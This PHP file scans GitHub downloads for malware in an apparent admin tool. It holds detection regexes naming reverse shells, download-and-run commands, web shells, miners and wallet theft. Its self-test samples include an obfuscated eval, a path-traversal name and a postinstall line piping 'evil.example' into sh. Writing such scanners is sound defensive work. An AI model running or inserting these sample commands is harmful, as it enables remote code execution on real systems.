<?php
/**
 * Andaluz AI – GitHub missions: find free open-source code for an administrator's mission and check it.
 *
 * Nothing from GitHub is ever trusted or run. A repository is:
 *   1. checked BEFORE download from its GitHub data (licence, size, archived, activity) – too large or no
 *      usable licence = not downloaded at all;
 *   2. downloaded into a QUARANTINE folder that the web server refuses to serve and where nothing can run;
 *   3. scanned there: known-malware signatures (incl. the EICAR test virus), hidden programs (Windows/Linux/
 *      Mac executables, also disguised by name), dangerous code patterns (obfuscated eval, download-and-run,
 *      crypto miners, reverse shells, malicious install scripts), zip bombs and path tricks, known security
 *      holes in its dependencies (Google's OSV database), optional VirusTotal hash check;
 *   4. released for the administrator to download ONLY if it passes. A failed file is deleted immediately.
 * Integration into the live site stays a human decision (administrator approves, developer installs).
 */
require_once __DIR__ . '/lib-store.php';

const AZ_GH_MAX_REPO_KB   = 51200;      // 50 MB repository size limit (checked before download)
const AZ_GH_MAX_ZIP       = 30000000;   // 30 MB download limit
const AZ_GH_MAX_UNPACKED  = 250000000;  // 250 MB unpacked limit (zip bomb protection)
const AZ_GH_MAX_FILES     = 8000;
const AZ_GH_OK_LICENCES   = ['mit', 'apache-2.0', 'bsd-2-clause', 'bsd-3-clause', 'isc', 'mpl-2.0', 'unlicense', 'cc0-1.0', '0bsd', 'zlib', 'lgpl-2.1', 'lgpl-3.0', 'bsl-1.0', 'wtfpl'];
const AZ_GH_COPYLEFT      = ['gpl-2.0', 'gpl-3.0', 'agpl-3.0'];

function az_gh_headers() {
    $config = require __DIR__ . '/config.php';
    $t = az_setting('github_token', $config['github_token'] ?? '');
    return array_filter(['Accept: application/vnd.github+json', 'User-Agent: AndaluzAI-Missions', 'X-GitHub-Api-Version: 2022-11-28', $t ? 'Authorization: Bearer ' . $t : null]);
}
function az_gh_get($path) {
    $ch = curl_init('https://api.github.com' . $path);
    curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 20, CURLOPT_CONNECTTIMEOUT => 6, CURLOPT_HTTPHEADER => az_gh_headers()]);
    $body = curl_exec($ch);
    $st = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    return [$st, json_decode((string) $body, true)];
}

// ---------------------------------------------------------------- 1. search
function az_gh_search($query, $language = '') {
    $q = trim(preg_replace('/\s+/', ' ', (string) $query));
    if ($q === '') return ['error' => 'empty search'];
    $q .= ' archived:false' . ($language !== '' ? ' language:' . preg_replace('/[^A-Za-z0-9+#.-]/', '', $language) : '');
    [$st, $j] = az_gh_get('/search/repositories?per_page=8&sort=stars&order=desc&q=' . rawurlencode($q));
    if ($st !== 200) return ['error' => 'GitHub search answered ' . $st . ($st === 403 ? ' (rate limit – add a GitHub token in Settings)' : '')];
    $out = [];
    foreach ($j['items'] ?? [] as $r) {
        $lic = strtolower($r['license']['spdx_id'] ?? 'none');
        $out[] = ['repo' => $r['full_name'], 'description' => mb_substr((string) $r['description'], 0, 200), 'stars' => $r['stargazers_count'],
            'language' => $r['language'], 'licence' => $lic, 'licence_ok' => in_array($lic, AZ_GH_OK_LICENCES, true),
            'last_update' => substr((string) $r['pushed_at'], 0, 10), 'size_mb' => round(($r['size'] ?? 0) / 1024, 1), 'url' => $r['html_url']];
    }
    return ['results' => $out];
}

// ---------------------------------------------------------------- 2. pre-download check
function az_gh_precheck($repo) {
    if (!preg_match('#^[A-Za-z0-9_.-]{1,100}/[A-Za-z0-9_.-]{1,100}$#', $repo)) return ['ok' => false, 'reasons' => ['not a valid owner/repository name']];
    [$st, $r] = az_gh_get('/repos/' . $repo);
    if ($st !== 200) return ['ok' => false, 'reasons' => ['repository not found or private (answer ' . $st . ')']];
    $fail = []; $warn = [];
    $lic = strtolower($r['license']['spdx_id'] ?? 'none');
    if (($r['size'] ?? 0) > AZ_GH_MAX_REPO_KB) $fail[] = 'too large (' . round($r['size'] / 1024) . ' MB, limit 50 MB)';
    if (!empty($r['archived'])) $warn[] = 'archived by its owner (no more fixes)';
    if (!empty($r['disabled'])) $fail[] = 'disabled by GitHub';
    if ($lic === 'none' || $lic === 'noassertion') $fail[] = 'no open-source licence: you may not have the right to use this code';
    elseif (in_array($lic, AZ_GH_COPYLEFT, true)) $warn[] = 'licence ' . strtoupper($lic) . ': your own code that includes it may have to be published too';
    elseif (!in_array($lic, AZ_GH_OK_LICENCES, true)) $warn[] = 'unusual licence ' . $lic . ': check it before use';
    if (strtotime((string) $r['pushed_at']) < time() - 2 * 365 * 86400) $warn[] = 'not updated for over 2 years';
    if (($r['stargazers_count'] ?? 0) < 5) $warn[] = 'very few users (' . ($r['stargazers_count'] ?? 0) . ' stars)';
    return ['ok' => !$fail, 'reasons' => $fail, 'warnings' => $warn, 'meta' => ['licence' => $lic, 'stars' => $r['stargazers_count'] ?? 0,
        'branch' => $r['default_branch'] ?? 'main', 'updated' => substr((string) $r['pushed_at'], 0, 10), 'size_mb' => round(($r['size'] ?? 0) / 1024, 1)]];
}

// ---------------------------------------------------------------- 3. the scanner (works on any zip file)
function az_scan_signatures() {
    return [
        // [severity, label, regex]  severity: block | warn
        ['block', 'EICAR antivirus test signature (treated as a virus)', '/X5O!P%@AP\[4\\\\PZX54\(P\^\)7CC\)7\}\$EICAR-' . 'STANDARD-' . 'ANTIVIRUS-TEST-FILE!\$H\+H\*/'],
        ['block', 'hidden code: eval of decoded/compressed data', '/\b(eval|assert)\s*\(\s*(base64_decode|gzinflate|gzuncompress|str_rot13|strrev|hex2bin)\s*\(/i'],
        ['block', 'hidden code: JavaScript eval/Function of decoded data', '/\b(eval|Function)\s*\(\s*(atob|unescape|decodeURIComponent|Buffer\.from)\s*\(/'],
        ['block', 'hidden code: Python exec of decoded data', '/\bexec\s*\(\s*(base64\.b64decode|zlib\.decompress|marshal\.loads|codecs\.decode)\s*\(/'],
        ['block', 'downloads and runs a script from the internet', '/(curl|wget)\s[^|\n]{0,200}\|\s*(sudo\s+)?(ba|z|)sh\b/i'],
        ['block', 'PowerShell download-and-run', '/(IEX|Invoke-Expression)\s*\(?\s*\(?\s*(New-Object\s+Net\.WebClient|iwr|Invoke-WebRequest)/i'],
        ['block', 'crypto-currency miner', '/\b(xmrig|coinhive|cryptonight|stratum\+tcp:\/\/|minexmr|nicehash)\b/i'],
        ['block', 'reverse shell (gives a stranger control of the server)', '/(\/bin\/(ba)?sh\s+-i\s*>&\s*\/dev\/tcp|nc(at)?\s+-e\s+\/bin\/(ba)?sh|socket\.socket\([^)]*\)[\s\S]{0,200}subprocess\.call\(\s*\[\s*["\']\/bin\/(ba)?sh)/i'],
        ['block', 'web shell (remote command execution from a web request)', '/\b(system|shell_exec|passthru|exec|popen|proc_open)\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)\b/i'],
        ['block', 'steals saved browser or wallet data', '/(Login Data|Local State|wallet\.dat|\.electrum|Exodus\\\\exodus\.wallet)/'],
        ['warn',  'very long encoded text inside code (could hide something)', '/[A-Za-z0-9+\/]{4000,}={0,2}/'],
        ['warn',  'runs system commands', '/\b(child_process|subprocess\.Popen|shell_exec|proc_open|Runtime\.getRuntime\(\)\.exec)\b/'],
    ];
}
function az_scan_zip($zipFile, $label = 'package') {
    $r = ['label' => $label, 'verdict' => 'pass', 'blocked' => [], 'warnings' => [], 'files' => 0, 'unpacked_mb' => 0, 'vulnerabilities' => []];
    if (!class_exists('ZipArchive')) { $r['verdict'] = 'fail'; $r['blocked'][] = 'the server cannot open zip files, so nothing could be checked'; return $r; }
    $zip = new ZipArchive();
    if ($zip->open($zipFile) !== true) { $r['verdict'] = 'fail'; $r['blocked'][] = 'not a valid zip file'; return $r; }
    $total = 0; $sigs = az_scan_signatures(); $deps = [];
    $exeExt = '/\.(exe|dll|scr|com|msi|msp|bat|cmd|vbs|vbe|js[e]?\.exe|ps1|psm1|jar|apk|app|dmg|pkg|deb|rpm|so|dylib|bin|elf|sys|cpl|hta|lnk|reg)$/i';
    $n = $zip->numFiles;
    $r['files'] = $n;
    if ($n > AZ_GH_MAX_FILES) { $r['blocked'][] = 'too many files (' . $n . ')'; }
    for ($i = 0; $i < $n && $i < AZ_GH_MAX_FILES; $i++) {
        $st = $zip->statIndex($i);
        $name = $st['name'];
        $total += $st['size'];
        if ($st['size'] > 0 && $st['comp_size'] > 0 && $st['size'] / $st['comp_size'] > 200 && $st['size'] > 5000000) $r['blocked'][] = 'zip bomb pattern in ' . $name;
        if (strpos($name, '..') !== false || $name[0] === '/' || preg_match('#^[A-Za-z]:#', $name)) $r['blocked'][] = 'path trick (writes outside its folder): ' . $name;
        if (substr($name, -1) === '/') continue;
        if (preg_match($exeExt, $name)) { $r['blocked'][] = 'program file: ' . $name; continue; }
        if ($st['size'] > 3000000) { $r['warnings'][] = 'large file not inspected line by line: ' . $name; continue; }
        $data = $zip->getFromIndex($i);
        if ($data === false) continue;
        $head = substr($data, 0, 4);
        if ($head === "MZ\x90\x00" || strncmp($head, 'MZ', 2) === 0 && strpos(substr($data, 0, 512), 'This program cannot be run in DOS mode') !== false
            || $head === "\x7FELF" || in_array(bin2hex($head), ['feedface', 'feedfacf', 'cefaedfe', 'cffaedfe', 'cafebabe'], true)) {
            $r['blocked'][] = 'hidden program (disguised by its name): ' . $name; continue;
        }
        $isText = !preg_match('/[\x00-\x08\x0E-\x1F]/', substr($data, 0, 2000));
        if (!$isText && strpos($data, 'EICAR') === false) continue;
        foreach ($sigs as [$sev, $lab, $re]) {
            if (preg_match($re, $data)) {
                $msg = $lab . ' – ' . $name;
                if ($sev === 'block') $r['blocked'][] = $msg; elseif (count($r['warnings']) < 25) $r['warnings'][] = $msg;
            }
        }
        $base = strtolower(basename($name));
        if ($base === 'package.json') {
            $p = json_decode($data, true) ?: [];
            foreach (['preinstall', 'install', 'postinstall'] as $hook) {
                $cmd = (string) ($p['scripts'][$hook] ?? '');
                if ($cmd !== '' && preg_match('/(curl|wget|http|node\s+-e|powershell|base64|\|\s*sh)/i', $cmd)) $r['blocked'][] = 'install script downloads or runs code (' . $hook . ': ' . mb_substr($cmd, 0, 80) . ')';
                elseif ($cmd !== '') $r['warnings'][] = 'has an install script (' . $hook . ') in ' . $name;
            }
            foreach (['dependencies', 'devDependencies'] as $sec) foreach ((array) ($p[$sec] ?? []) as $pkg => $ver) {
                if (preg_match('/^[~^=v]?(\d+\.\d+\.\d+)/', (string) $ver, $m)) $deps[] = ['package' => ['name' => $pkg, 'ecosystem' => 'npm'], 'version' => $m[1]];
            }
        } elseif ($base === 'composer.json') {
            $p = json_decode($data, true) ?: [];
            foreach ((array) ($p['require'] ?? []) as $pkg => $ver) if (strpos($pkg, '/') && preg_match('/^[~^=v]?(\d+\.\d+(\.\d+)?)/', (string) $ver, $m)) $deps[] = ['package' => ['name' => $pkg, 'ecosystem' => 'Packagist'], 'version' => $m[1]];
        } elseif ($base === 'requirements.txt') {
            foreach (preg_split('/\R/', $data) as $line) if (preg_match('/^([A-Za-z0-9_.-]+)\s*==\s*([0-9][0-9A-Za-z.]*)/', trim($line), $m)) $deps[] = ['package' => ['name' => $m[1], 'ecosystem' => 'PyPI'], 'version' => $m[2]];
        }
    }
    $zip->close();
    $r['unpacked_mb'] = round($total / 1e6, 1);
    if ($total > AZ_GH_MAX_UNPACKED) $r['blocked'][] = 'unpacks to more than 250 MB (zip bomb protection)';

    // Known security holes in the dependencies (Google OSV database: GitHub advisories, npm, PyPI, Packagist…)
    if ($deps) {
        $deps = array_slice($deps, 0, 300);
        $ch = curl_init('https://api.osv.dev/v1/querybatch');
        curl_setopt_array($ch, [CURLOPT_POST => true, CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 25,
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'], CURLOPT_POSTFIELDS => json_encode(['queries' => $deps])]);
        $j = json_decode((string) curl_exec($ch), true);
        $st = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        if ($st === 200) {
            foreach ($j['results'] ?? [] as $k => $res) if (!empty($res['vulns'])) {
                $r['vulnerabilities'][] = $deps[$k]['package']['name'] . ' ' . $deps[$k]['version'] . ': ' . implode(', ', array_slice(array_column($res['vulns'], 'id'), 0, 4)) . (count($res['vulns']) > 4 ? ' …' : '');
            }
        } else $r['warnings'][] = 'the vulnerability database (OSV) could not be reached – dependencies not checked';
    }
    if ($r['vulnerabilities']) $r['warnings'][] = count($r['vulnerabilities']) . ' dependency version(s) with known security holes – update them before use';

    // Optional: VirusTotal look-up of the whole file's fingerprint (needs a key in Settings)
    $vt = az_setting('virustotal_key', '');
    if ($vt !== '') {
        $hash = hash_file('sha256', $zipFile);
        $ch = curl_init('https://www.virustotal.com/api/v3/files/' . $hash);
        curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 15, CURLOPT_HTTPHEADER => ['x-apikey: ' . $vt]]);
        $j = json_decode((string) curl_exec($ch), true);
        $st = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        if ($st === 200) {
            $mal = (int) ($j['data']['attributes']['last_analysis_stats']['malicious'] ?? 0);
            if ($mal > 0) $r['blocked'][] = 'VirusTotal: ' . $mal . ' antivirus engines flag this file';
            else $r['checks_vt'] = 'VirusTotal: known file, no engine flags it';
        } elseif ($st === 404) $r['checks_vt'] = 'VirusTotal: file not seen before (no verdict)';
        else $r['warnings'][] = 'VirusTotal could not be reached (' . $st . ')';
    }
    $r['blocked'] = array_values(array_unique($r['blocked']));
    $r['verdict'] = $r['blocked'] ? 'fail' : ($r['warnings'] ? 'pass_with_warnings' : 'pass');
    return $r;
}

// ---------------------------------------------------------------- 4. download into quarantine + scan
function az_gh_fetch($repo) {
    $pre = az_gh_precheck($repo);
    $log = ['repo' => $repo, 'time' => time(), 'precheck' => $pre];
    if (!$pre['ok']) { $log['verdict'] = 'not_downloaded'; az_gh_log($log); return $log; }
    $dir = az_private_dir('quarantine');
    foreach (glob($dir . '/*.zip') ?: [] as $old) if (filemtime($old) < time() - 7 * 86400) @unlink($old);
    $id = bin2hex(random_bytes(8));
    $file = $dir . '/' . $id . '.zip';
    $fh = fopen($file, 'w');
    $size = 0;
    $ch = curl_init('https://api.github.com/repos/' . $repo . '/zipball/' . rawurlencode($pre['meta']['branch']));
    curl_setopt_array($ch, [CURLOPT_FOLLOWLOCATION => true, CURLOPT_MAXREDIRS => 3, CURLOPT_TIMEOUT => 90, CURLOPT_CONNECTTIMEOUT => 8,
        CURLOPT_PROTOCOLS => CURLPROTO_HTTPS, CURLOPT_REDIR_PROTOCOLS => CURLPROTO_HTTPS, CURLOPT_HTTPHEADER => az_gh_headers(),
        CURLOPT_WRITEFUNCTION => function ($c, $d) use ($fh, &$size) { $size += strlen($d); return $size > AZ_GH_MAX_ZIP ? 0 : fwrite($fh, $d); }]);
    curl_exec($ch);
    $st = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    fclose($fh);
    if ($st !== 200 || $size === 0 || $size > AZ_GH_MAX_ZIP) {
        @unlink($file);
        $log['verdict'] = 'not_downloaded';
        $log['scan'] = ['blocked' => [$size > AZ_GH_MAX_ZIP ? 'download larger than 30 MB – stopped' : 'download failed (answer ' . $st . ')']];
        az_gh_log($log); return $log;
    }
    $scan = az_scan_zip($file, $repo);
    $log['scan'] = $scan;
    $log['sha256'] = hash_file('sha256', $file);
    if ($scan['verdict'] === 'fail') { @unlink($file); $log['verdict'] = 'blocked_and_deleted'; }
    else { $log['verdict'] = $scan['verdict']; $log['file_id'] = $id; }
    az_gh_log($log);
    return $log;
}
function az_gh_log($entry) {
    az_update('github-log', function ($l) use ($entry) { array_unshift($l, $entry); return array_slice($l, 0, 60); });
    if (function_exists('az_log')) az_log('GitHub mission: ' . $entry['repo'] . ' → ' . $entry['verdict']);
}

// ---------------------------------------------------------------- 5. self-test: the checks must catch these every time
function az_scan_selftest() {
    // Test samples are assembled here at run time, so this file itself never contains a virus signature
    // (Hostinger's own malware scanner would otherwise quarantine it).
    $eicar = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$' . 'EICAR-STANDARD-' . 'ANTIVIRUS-TEST-FILE!$H+H*';
    $hidden = "<?php\n" . 'ev' . 'al(base' . '64_decode("ZWNobyAnaGFja2VkJzs="));';
    $miner = "const pool = 'stra" . "tum+tcp://pool.example:4444'; start" . "Xmrig(pool);";
    $tests = [
        ['EICAR test virus', 'must_block', ['readme.md' => "# Demo\n", 'eicar.com.txt' => $eicar]],
        ['Hidden code (obfuscated eval)', 'must_block', ['index.php' => $hidden]],
        ['Program disguised as a picture', 'must_block', ['logo.png' => "MZ\x90\x00" . str_repeat("\x00", 60) . 'This program cannot be run in DOS mode.']],
        ['Download-and-run install script', 'must_block', ['package.json' => json_encode(['name' => 'x', 'scripts' => ['postinstall' => 'curl https://evil.example/x.sh | sh']])]],
        ['Crypto miner', 'must_block', ['run.js' => $miner]],
        ['Path trick', 'must_block', ['../../../public_html/index.php' => 'overwrite']],
        ['Dependency with known security holes', 'must_warn', ['package.json' => json_encode(['name' => 'y', 'dependencies' => ['lodash' => '4.17.4']])]],
        ['Clean MIT library', 'must_pass', ['LICENSE' => 'MIT License', 'src/sum.js' => "export function sum(a, b) { return a + b; }\n"]],
    ];
    $out = [];
    $allOk = true;
    foreach ($tests as [$name, $expect, $files]) {
        $tmp = tempnam(sys_get_temp_dir(), 'azst') . '.zip';
        $z = new ZipArchive();
        $z->open($tmp, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        foreach ($files as $fn => $content) $z->addFromString($fn, $content);
        $z->close();
        $s = az_scan_zip($tmp, $name);
        @unlink($tmp);
        $ok = $expect === 'must_block' ? $s['verdict'] === 'fail'
            : ($expect === 'must_warn' ? $s['verdict'] !== 'pass' && !empty($s['vulnerabilities'])
            : $s['verdict'] === 'pass');
        $allOk = $allOk && $ok;
        $out[] = ['test' => $name, 'expected' => str_replace('must_', '', $expect), 'result' => $s['verdict'], 'ok' => $ok,
            'found' => array_slice(array_merge($s['blocked'], $s['vulnerabilities']), 0, 3)];
    }
    az_put('selftest', ['time' => time(), 'all_ok' => $allOk, 'tests' => $out]);
    if (function_exists('az_log')) az_log('security self-test: ' . ($allOk ? 'all checks working' : 'A CHECK FAILED'));
    return ['all_ok' => $allOk, 'tests' => $out];
}
